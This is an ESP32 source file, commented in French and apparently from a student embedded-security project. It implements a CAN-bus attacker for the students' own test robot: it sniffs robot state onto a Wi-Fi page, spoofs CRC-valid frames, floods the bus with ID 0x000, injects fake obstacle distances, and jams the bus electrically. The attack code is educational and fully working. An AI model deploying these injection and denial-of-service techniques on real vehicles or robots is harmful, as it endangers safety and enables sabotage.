// =====================================================================
//  ESP 2 — ATTAQUANT CAN  (PFE Sécurité des systèmes embarqués)
//  BANC D'ESSAI ISOLÉ UNIQUEMENT — données synthétiques, nos propres cartes.
//
//    1) SNIFFING / EXFILTRATION : écoute tout le bus (couleur gyrophare, distances,
//       position) et l'affiche sur SA page web -> perte de confidentialité.
//       On voit l'état du robot et on TRACE son déplacement.
//    2) SPOOFING : injecte de fausses trames 0x080 -> le gyrophare ment.
//    3) FLOOD (DoS) : sature le bus -> le gyrophare se fige -> indisponibilité.
//
//  Câblage : G16 -> CTX, G17 -> CRX, 3V3, GND. Bout de bus (120 Ω gardée).
//  Accès : Wi-Fi « SNIFFER-ROBOT » (mdp attaque123) puis http://192.168.4.1
//
//  NOUVEAU ROBOT (01/12/2026, copie dans nouveauROBOT/esp_attaque) : BOUTON VERT sur G4 (autre patte -> GND).
//    - au démarrage : attaque INACTIVE -> pas de Wi-Fi, pilote CAN arrêté, G16 forcée à 1 (état récessif) :
//      l'ESP est invisible sur le bus ;
//    - 1 appui : ACTIVE (Wi-Fi « SNIFFER-ROBOT », écoute du bus, page web) ; LED bleue intégrée (G2) allumée ;
//    - 1 nouvel appui : INACTIVE (toute attaque en cours est arrêtée).
//  Alimentation : VIN <- 5V_S du robot (débrancher VIN avant de téléverser par l'USB).
//  [02/12] Écoute SILENCIEUSE (listen-only) hors injection ; FLOOD = vrai DoS (ID 0x000 en continu) ;
//  la page montre l'état du CAN de l'espion et grise les valeurs périmées (> 1,5 s).
// =====================================================================
#include <WiFi.h>
#include <WebServer.h>
#include "driver/twai.h"

const gpio_num_t CAN_TX = GPIO_NUM_16;
const gpio_num_t CAN_RX = GPIO_NUM_17;
const int BOUTON_VERT = 4;              // [NOUVEAU] bouton poussoir vers GND (pull-up interne)
const int LED_ATTAQUE = 2;              // [NOUVEAU] LED bleue intégrée : allumée = attaque active
bool actif = false;                     // [NOUVEAU] mode attaque actif ?
const char* AP_SSID = "SNIFFER-ROBOT";
const char* AP_PASS = "attaque123";

const uint32_t ID_GYRO = 0x080, ID_ETAT = 0x021, ID_ULTRA = 0x150, ID_ODO = 0x110;

WebServer serveur(80);

// données volées
volatile uint8_t  volCmd = 0, volAff = 0, volUltra[5] = {255,255,255,255,255};
volatile int16_t  volX = 0, volY = 0, volCap = 0;
volatile uint32_t nbGyro = 0, nbUltra = 0, nbOdo = 0, dernTrameMs = 0;
volatile bool     canOk = false;

// attaque
volatile uint8_t  attaque = 0;          // 0=off 1=vert 2=blanc 3=rouge 9=flood
volatile uint8_t  compteurInj = 0;
volatile uint32_t nbInjecte = 0;

uint8_t crc8(uint32_t id, const uint8_t* d) {
  uint8_t b[9] = {(uint8_t)(id & 0xFF), (uint8_t)(id >> 8), d[0], d[1], d[2], d[3], d[4], d[5], d[6]};
  uint8_t c = 0xFF;
  for (uint8_t k = 0; k < 9; k++) { c ^= b[k]; for (int i = 0; i < 8; i++) c = (c & 0x80) ? (uint8_t)((c << 1) ^ 0x1D) : (uint8_t)(c << 1); }
  return c ^ 0xFF;
}
const char* nomCoul(uint8_t c) { return c==1?"vert":c==2?"blanc":c==3?"rouge":"eteint"; }

// [02/12] Deux modes CAN :
//  - ÉCOUTE SILENCIEUSE (listen-only) tant qu'aucune attaque n'est lancée : l'ESP lit tout mais n'émet RIEN sur le
//    bus (ni accusé de réception, ni trame d'erreur) -> espion invisible, il ne peut ni perturber le robot ni se
//    couper du bus (« bus-off ») à cause des erreurs ;
//  - NORMAL seulement pendant une injection (ROUGE / BLANC / VERT / FLOOD).
// Le mode se choisit à l'installation du pilote : on le réinstalle quand on change (quelques ms).
bool canNormal = false;                 // mode actuel du pilote

bool demarrerCan(bool normal) {
  twai_general_config_t g = TWAI_GENERAL_CONFIG_DEFAULT(CAN_TX, CAN_RX, normal ? TWAI_MODE_NORMAL : TWAI_MODE_LISTEN_ONLY);
  g.rx_queue_len = 40; g.tx_queue_len = 20;
  g.alerts_enabled = TWAI_ALERT_BUS_OFF | TWAI_ALERT_BUS_RECOVERED;
  twai_timing_config_t t = TWAI_TIMING_CONFIG_500KBITS();
  twai_filter_config_t f = TWAI_FILTER_CONFIG_ACCEPT_ALL();
  if (twai_driver_install(&g, &t, &f) != ESP_OK) return false;
  canNormal = normal;
  return twai_start() == ESP_OK;
}

void arreterCan() {
  if (canOk) {
    // [02/12] le pilote ne se désinstalle que s'il est arrêté ou coupé (bus-off) : s'il est en reprise après un
    // bus-off, on attend la fin de la reprise (sinon il restait bloqué et l'espion affichait « arrêté »)
    twai_status_info_t st = {};
    twai_get_status_info(&st);
    if (st.state == TWAI_STATE_RUNNING) twai_stop();
    uint32_t t0 = millis();
    while (st.state == TWAI_STATE_RECOVERING && millis() - t0 < 300) { delay(2); twai_get_status_info(&st); }
    twai_driver_uninstall();
  }
  canOk = false;
}

// [02/12] BROUILLAGE (jamming) = vrai déni de service, au niveau ÉLECTRIQUE : le pilote CAN est retiré et la broche
// d'émission (G16 -> CTX) est forcée à 0 en permanence : le module maintient le bus à l'état « dominant » sans aucun
// trou. Plus personne ne peut émettre (la CFM et l'Arduino finissent coupés du bus). Au STOP, la broche revient à 1
// (récessif) et tout le monde repart seul. Limité à 15 s pour ne pas laisser le bus bloqué par oubli.
// (Le FLOOD par trames ID 0x000 ne suffit pas : entre deux trames de l'espion, la CFM et l'Arduino glissent les leurs.)
bool brouillage = false;
uint32_t debutBrouillage = 0;
const uint32_t BROUILLAGE_MAX_MS = 15000;

void commencerBrouillage() {
  arreterCan();
  pinMode(CAN_TX, OUTPUT);
  digitalWrite(CAN_TX, LOW);             // dominant permanent
  brouillage = true;
  debutBrouillage = millis();
  Serial.println(">>> BROUILLAGE : bus CAN bloque (dominant permanent)");
}

void finirBrouillage() {
  digitalWrite(CAN_TX, HIGH);            // récessif : le bus se libère
  brouillage = false;
  Serial.println(">>> BROUILLAGE termine : bus libere");
}

// passe en mode normal (injection) ou en écoute silencieuse, seulement si ça change
void choisirModeCan(bool normal) {
  if (canOk && canNormal == normal) return;
  arreterCan();
  canOk = demarrerCan(normal);
  Serial.printf(">>> CAN : %s %s\n", normal ? "mode NORMAL (injection)" : "ECOUTE SILENCIEUSE", canOk ? "" : "(ERREUR)");
}

void sniffer() {
  uint32_t a;
  if (twai_read_alerts(&a, 0) == ESP_OK) {
    if (a & TWAI_ALERT_BUS_OFF) twai_initiate_recovery();
    if (a & TWAI_ALERT_BUS_RECOVERED) twai_start();
  }
  twai_message_t m;
  while (twai_receive(&m, 0) == ESP_OK) {
    if (m.extd || m.rtr || m.data_length_code < 2) continue;
    dernTrameMs = millis();
    if (m.identifier == ID_GYRO)  { volCmd = m.data[0]; nbGyro++; }
    else if (m.identifier == ID_ETAT)  { volAff = m.data[0]; }
    else if (m.identifier == ID_ULTRA) { for (int i=0;i<5;i++) volUltra[i]=m.data[i]; nbUltra++; }
    else if (m.identifier == ID_ODO)   {
      volX = (int16_t)(m.data[0] | (m.data[1] << 8));
      volY = (int16_t)(m.data[2] | (m.data[3] << 8));
      volCap = (int16_t)(m.data[4] | (m.data[5] << 8));
      nbOdo++;
    }
  }
}

// SPOOFING : fausse trame 0x080 (couleur du gyrophare) avec un CRC8 valide, recalculé par l'attaquant
void injecter() {
  twai_message_t m = {};
  m.identifier = ID_GYRO; m.data_length_code = 8;
  m.data[0] = attaque; m.data[1] = compteurInj++;
  m.data[7] = crc8(ID_GYRO, m.data);
  if (twai_transmit(&m, 0) == ESP_OK) nbInjecte++;
}

// [02/12] ROBOT FOU = flood CIBLÉ de fausses données (~200 trames/s de chaque, 20 fois plus que les vraies) :
//  - 0x150 « obstacle devant à 25 cm » : la navigation de la CFM pivote sans fin -> le robot tourne sur place ;
//  - 0x080 couleur tirée au hasard toutes les 0,25 s : le gyrophare clignote au hasard.
// Pas de saturation à 100 % : sinon collisions avec les trames de même ID de la CFM / de l'Arduino -> la CFM
// accumulerait des erreurs, se couperait du bus (bus-off) et ne recevrait plus les fausses distances.
void robotFou() {
  static uint32_t tChange = 0;
  static uint8_t couleur = 1, cpt = 0;
  if (millis() - tChange >= 250) { tChange = millis(); couleur = 1 + esp_random() % 3; }   // 1 vert 2 blanc 3 rouge
  twai_message_t d = {};                      // fausses distances : avant 25 cm, rien ailleurs
  d.identifier = ID_ULTRA; d.data_length_code = 8;
  d.data[0] = 25; d.data[1] = 255; d.data[2] = 255; d.data[3] = 255; d.data[4] = 255; d.data[5] = cpt;
  d.data[7] = crc8(ID_ULTRA, d.data);
  twai_message_t g = {};                      // fausse couleur
  g.identifier = ID_GYRO; g.data_length_code = 8;
  g.data[0] = couleur; g.data[1] = cpt++;
  g.data[7] = crc8(ID_GYRO, g.data);
  if (twai_transmit(&d, 0) == ESP_OK) nbInjecte++;
  if (twai_transmit(&g, 0) == ESP_OK) nbInjecte++;
}

// [02/12] FLOOD = vrai DÉNI DE SERVICE : trames d'identifiant 0x000 (la plus haute priorité CAN) envoyées en continu.
// L'arbitrage CAN fait toujours gagner l'ID le plus petit -> la CFM et l'Arduino ne peuvent plus émettre :
// plus d'ordres au gyrophare (rouge de sécurité), plus de distances (la navigation s'arrête).
// (Avant : 1 trame 0x080 toutes les 4 ms, soit ~6 % du bus seulement.)
void inonder() {
  twai_message_t m = {};
  m.identifier = 0x000; m.data_length_code = 8;   // données à 0
  while (twai_transmit(&m, 0) == ESP_OK) nbInjecte++;   // remplit la file d'émission : le bus ne se libère jamais
}

// ---------------- page web ----------------
#include "page.h"   // [02/12] page web refaite, plus claire (fichier separe)

void handleData() {
  uint32_t age = millis() - dernTrameMs;
  if (dernTrameMs == 0) age = 999999;
  // [02/12] état du CAN de l'espion : mode, état du contrôleur, compteurs d'erreurs
  twai_status_info_t st = {};
  const char* etat = "arrete";
  if (canOk && twai_get_status_info(&st) == ESP_OK)
    etat = st.state == TWAI_STATE_RUNNING ? "actif" : st.state == TWAI_STATE_BUS_OFF ? "COUPE (bus-off)"
         : st.state == TWAI_STATE_RECOVERING ? "reprise" : "arrete";
  char j[480];
  snprintf(j, sizeof j,
    "{\"cmd\":\"%s\",\"aff\":\"%s\",\"u\":[%u,%u,%u,%u,%u],\"x\":%d,\"y\":%d,\"cap\":%d,"
    "\"ng\":%lu,\"nu\":%lu,\"age\":%lu,\"att\":\"%s\",\"ni\":%lu,"
    "\"md\":\"%s\",\"st\":\"%s\",\"te\":%lu,\"re\":%lu,\"be\":%lu,\"rm\":%lu}",
    nomCoul(volCmd), nomCoul(volAff),
    volUltra[0], volUltra[1], volUltra[2], volUltra[3], volUltra[4],
    volX, volY, volCap, (unsigned long)nbGyro, (unsigned long)nbUltra, (unsigned long)age,
    attaque==0?"off":attaque==9?"FLOOD":attaque==10?"ROBOT FOU":attaque==11?"BROUILLAGE":nomCoul(attaque), (unsigned long)nbInjecte,
    !canOk ? "arret" : canNormal ? "normal" : "ecoute", etat,
    (unsigned long)st.tx_error_counter, (unsigned long)st.rx_error_counter,
    (unsigned long)st.bus_error_count, (unsigned long)st.rx_missed_count);
  serveur.send(200, "application/json", j);
}

void handleAttack() {
  String t = serveur.arg("type");
  if (t == "vert") attaque = 1; else if (t == "blanc") attaque = 2;
  else if (t == "rouge") attaque = 3; else if (t == "flood") attaque = 9;
  else if (t == "fou") attaque = 10;     // [02/12] robot fou : fausses distances + couleurs aléatoires
  else if (t == "brouillage") attaque = 11;   // [02/12] brouillage électrique du bus
  else attaque = 0;
  serveur.send(200, "text/plain", "ok");
}

// [NOUVEAU] mode attaque ACTIF : Wi-Fi + page web + écoute du bus
void activer() {
  WiFi.mode(WIFI_AP);
  WiFi.softAP(AP_SSID, AP_PASS);
  serveur.begin();
  canOk = demarrerCan(false);            // [02/12] écoute silencieuse tant qu'aucune attaque n'est lancée
  actif = true;
  digitalWrite(LED_ATTAQUE, HIGH);
  Serial.printf(">>> ATTAQUE ACTIVE : Wi-Fi \"%s\" (mdp %s), page http://%s | CAN : %s\n",
                AP_SSID, AP_PASS, WiFi.softAPIP().toString().c_str(), canOk ? "OK (sniffer actif)" : "ERREUR");
}

// [NOUVEAU] mode attaque INACTIF : plus de Wi-Fi, plus de CAN, G16 forcée à l'état récessif
void desactiver() {
  attaque = 0;
  arreterCan();
  pinMode(CAN_TX, OUTPUT); digitalWrite(CAN_TX, HIGH);   // TX à 1 = récessif : n'influence jamais le bus
  if (actif) {                           // [01/12] Wi-Fi / serveur coupés SEULEMENT s'ils ont été démarrés :
    serveur.stop();                      // couper un Wi-Fi jamais démarré faisait planter l'ESP au démarrage
    WiFi.softAPdisconnect(true);         // (« esp_netif … Missing mandatory configuration » -> abort)
    WiFi.mode(WIFI_OFF);
  }
  actif = false;
  digitalWrite(LED_ATTAQUE, LOW);
  Serial.println(">>> ATTAQUE INACTIVE : Wi-Fi coupe, ESP invisible sur le bus CAN");
}

// [NOUVEAU] bouton vert : un appui (anti-rebond 50 ms) bascule actif / inactif
void lireBouton() {
  static bool etatStable = HIGH, dernierLu = HIGH;
  static uint32_t tChangement = 0;
  bool lu = digitalRead(BOUTON_VERT);
  if (lu != dernierLu) { dernierLu = lu; tChangement = millis(); }
  if (millis() - tChangement >= 50 && lu != etatStable) {
    etatStable = lu;
    if (etatStable == LOW) { if (actif) desactiver(); else activer(); }   // LOW = appuyé
  }
}

void setup() {
  Serial.begin(115200);
  delay(300);
  pinMode(BOUTON_VERT, INPUT_PULLUP);
  pinMode(LED_ATTAQUE, OUTPUT);
  Serial.println("\n=== ESP ATTAQUANT (bouton vert sur G4 : activer / desactiver) ===");
  serveur.on("/", []() { serveur.send_P(200, "text/html", PAGE); });
  serveur.on("/data", handleData);
  serveur.on("/attack", handleAttack);
  desactiver();                          // [NOUVEAU] inactif au démarrage
}

void loop() {
  static uint32_t tInj = 0, tLog = 0;
  uint32_t now = millis();
  lireBouton();
  // [02/12] COMMANDES PAR LE CÂBLE USB (tests depuis le PC, sans le téléphone) :
  //   a = activer   i = désactiver   r = ROUGE   b = BLANC   v = VERT   x = ROBOT FOU   f = FLOOD   s = STOP
  while (Serial.available()) {
    char c = Serial.read();
    int nouvelle = -1;
    if (c == 'r') nouvelle = 3; else if (c == 'b') nouvelle = 2; else if (c == 'v') nouvelle = 1;
    else if (c == 'x') nouvelle = 10; else if (c == 'f') nouvelle = 9; else if (c == 's') nouvelle = 0;
    else if (c == 'j') nouvelle = 11;    // [02/12] brouillage
    else if (c == 'a') { if (!actif) activer(); continue; }
    else if (c == 'i') { if (actif) desactiver(); continue; }
    if (nouvelle < 0) continue;
    if (!actif && nouvelle != 0) activer();
    attaque = nouvelle;
    Serial.printf(">>> commande USB : attaque = %s\n",
                  attaque==0?"off":attaque==9?"FLOOD":attaque==10?"ROBOT FOU":attaque==11?"BROUILLAGE":nomCoul(attaque));
  }
  if (!actif) return;                    // [NOUVEAU] inactif : rien sur le bus, pas de Wi-Fi
  serveur.handleClient();
  // [02/12] brouillage : pas de pilote CAN, broche forcée ; arrêt automatique après 15 s
  if (attaque == 11) {
    if (!brouillage) commencerBrouillage();
    if (millis() - debutBrouillage > BROUILLAGE_MAX_MS) { attaque = 0; Serial.println(">>> brouillage arrete automatiquement (15 s max)"); }
  }
  if (attaque != 11 && brouillage) finirBrouillage();
  if (!brouillage) choisirModeCan(attaque != 0);   // [02/12] écoute silencieuse sauf pendant une injection
  if (canOk) sniffer();
  static uint32_t tFou = 0;
  if (canOk && attaque == 9) inonder();  // [02/12] FLOOD : file d'émission toujours pleine (ID 0x000)
  else if (canOk && attaque == 10) { if (now - tFou >= 5) { tFou = now; robotFou(); } }   // [02/12] toutes les 5 ms
  // spoofing : 1 trame / 5 ms ([02/12] était 30 ms : l'Arduino ne garde que 2 trames en mémoire (MCP2515) et en perd
  // pendant ses mesures ultrasons -> à 33/s, les vrais ordres de la CFM gagnaient souvent : rouge faible et fugace)
  else if (canOk && attaque != 0 && now - tInj >= 5) { tInj = now; injecter(); }
  if (now - tLog >= 1000) {
    tLog = now;
    twai_status_info_t st = {};          // [02/12] état du CAN de l'espion dans le journal
    if (canOk) twai_get_status_info(&st);
    Serial.printf("CAN espion : %s, etat %d, err TX %lu RX %lu, a envoyer %lu | ",
                  !canOk ? "arrete" : canNormal ? "NORMAL" : "ecoute", (int)st.state,
                  (unsigned long)st.tx_error_counter, (unsigned long)st.rx_error_counter, (unsigned long)st.msgs_to_tx);
    Serial.printf("sniff cmd=%s aff=%s ultra=%u,%u,%u,%u,%u x=%d y=%d cap=%d | gyro=%lu odo=%lu | att=%s inj=%lu\n",
                  nomCoul(volCmd), nomCoul(volAff), volUltra[0],volUltra[1],volUltra[2],volUltra[3],volUltra[4],
                  volX, volY, volCap, (unsigned long)nbGyro, (unsigned long)nbOdo,
                  attaque==0?"off":attaque==9?"FLOOD":attaque==10?"ROBOT FOU":attaque==11?"BROUILLAGE":nomCoul(attaque), (unsigned long)nbInjecte);
  }
}
